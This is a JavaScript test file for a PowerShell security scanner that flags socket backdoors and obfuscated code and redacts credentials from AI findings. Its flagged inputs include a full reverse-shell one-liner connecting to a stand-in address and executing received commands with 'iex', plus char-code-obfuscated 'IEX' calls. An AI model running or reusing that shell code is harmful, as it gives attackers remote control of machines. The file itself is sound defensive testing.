import assert from "node:assert/strict";
import { createRequire } from "node:module";
import test from "node:test";

const { applyAIFindings, buildCodeContext, redactSecrets, runPatternChecks } =
  createRequire(import.meta.url)("./security-scan.cjs");

const malicious = (content) =>
  runPatternChecks([{ path: "script.ps1", content }]).checks
    .noMaliciousPatterns;

test("port and TLS checks are not flagged as backdoors", () => {
  assert.equal(
    malicious(`$Client = New-Object System.Net.Sockets.TcpClient
$Async = $Client.BeginConnect($ComputerName, 443, $null, $null)
$Client.EndConnect($Async)
$Client.Close()`).passed,
    true,
  );
  assert.equal(
    malicious(`$tcp = New-Object Net.Sockets.TcpClient("example.com", 443)
$ssl = New-Object Net.Security.SslStream($tcp.GetStream())
$ssl.AuthenticateAsClient("example.com")`).passed,
    true,
  );
});

test("unrelated reads and script blocks elsewhere in the file are not flagged", () => {
  const gap = "\n# other code".repeat(70);
  assert.equal(
    malicious(`$Client = New-Object System.Net.Sockets.TcpClient
$Client.Close()${gap}
$Module = New-Module -ScriptBlock ([scriptblock]::Create($Code))
$Content = $Reader.ReadToEnd()`).passed,
    true,
  );
});

test("sockets that execute what they receive are flagged", () => {
  const shells = [
    "$client = New-Object System.Net.Sockets.TCPClient('192.0.2.1',4444)",
    "$c = New-Object Net.Sockets.TCPClient('192.0.2.1',4444)",
    "$c = [System.Net.Sockets.TcpClient]::new('192.0.2.1',4444)",
  ].map(
    (connect) => `${connect}
$i = $stream.Read($bytes, 0, $bytes.Length)
$out = iex $data`,
  );
  shells.push(
    "$client = New-Object System.Net.Sockets.TCPClient('192.0.2.1',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object System.Text.ASCIIEncoding).GetString($bytes,0,$i);$out = (iex $data 2>&1 | Out-String)}",
  );
  for (const shell of shells) {
    const check = malicious(shell);
    assert.equal(check.passed, false, shell);
    assert.match(check.reason, /Socket-based backdoor.*lines: 1/);
  }
});

test("AI context always contains code and respects the limit", () => {
  const files = [
    { path: "big.ps1", content: "a".repeat(50) },
    { path: "next.ps1", content: "b".repeat(50) },
  ];
  const oversized = buildCodeContext(files, 40);
  assert.ok(oversized.includes("big.ps1 (truncated)"));
  assert.ok(oversized.includes("a".repeat(40)));
  assert.ok(!oversized.includes("a".repeat(41)));
  assert.ok(!oversized.includes("next.ps1"));

  const partial = buildCodeContext(files, 60);
  assert.ok(partial.includes("a".repeat(50)));
  assert.ok(partial.includes("next.ps1 (truncated)"));
  assert.ok(partial.includes("b".repeat(10)));
  assert.ok(!partial.includes("b".repeat(11)));
});

const obfuscated = (content) =>
  runPatternChecks([{ path: "script.ps1", content }]).checks.noObfuscatedCode;

test("character lists in string methods are not obfuscation", () => {
  assert.equal(
    obfuscated(
      "$x = $Xml.TrimStart([char]0xFEFF, [char]0x20, [char]0x09, [char]0x0D)",
    ).passed,
    true,
  );
  for (const code of [
    "& ([char]73+[char]69+[char]88)",
    "$x = [char]73,[char]69,[char]88 -join ''",
    "$a.Trim([char]32); & ([char]73+[char]69+[char]88)",
    "$a.Trim([char]73+[char]69+[char]88)",
  ]) {
    assert.equal(obfuscated(code).passed, false, code);
  }
});

// Built at runtime so that no secret-shaped value is stored in the repository.
const fakeSecret = "abc8" + "Q~" + "Zz9".repeat(11) + "x";

test("credentials are removed from AI text", () => {
  for (const secret of [
    fakeSecret,
    "ghp_" + "a1B2".repeat(9),
    "AKIA" + "A1".repeat(8),
    "Aa1".repeat(12),
  ]) {
    const text = redactSecrets(`Found ${secret} in the script.`);
    assert.equal(text, "Found [redacted] in the script.");
  }
  assert.equal(
    redactSecrets("The tool's password is 'Welcome1' (`Welcome1`).", {
      quoted: true,
    }),
    "The tool's password is '[redacted]' (`[redacted]`).",
  );
  const harmless =
    "Uses `Invoke-Expression` in Resources/Remediation/remediate.ps1 for app 799ebcfa-0000-4e72-baaf-a35126464d67.";
  assert.equal(redactSecrets(harmless), harmless);
});

test("AI weaknesses become notes, malicious code and secrets fail", () => {
  const { checks, notes } = runPatternChecks([]);
  const finding = (type, category, severity = "high", description = "x") => ({
    type,
    category,
    severity,
    description,
    file: "a.ps1",
  });
  applyAIFindings(checks, notes, [
    finding("malicious", "weakness"),
    finding("remote_exec", "weakness", "low"),
    finding("exfiltration", "malicious", "medium"),
    finding("cred_theft", "malicious"),
    finding("obfuscation", undefined),
    finding("secrets", "exposed_secret", "high", `Secret ${fakeSecret}`),
    finding("unknown", "malicious"),
    null,
  ]);
  assert.deepEqual(
    Object.keys(checks).filter((key) => !checks[key].passed),
    ["noObfuscatedCode", "noCredentialTheft", "noHardcodedSecrets"],
  );
  assert.equal(checks.noHardcodedSecrets.reason, "Secret [redacted]");
  assert.deepEqual(notes, [
    {
      check: "noMaliciousPatterns",
      pattern: "x",
      file: "a.ps1",
      githubLink: null,
    },
  ]);
  applyAIFindings(checks, notes, undefined);
});
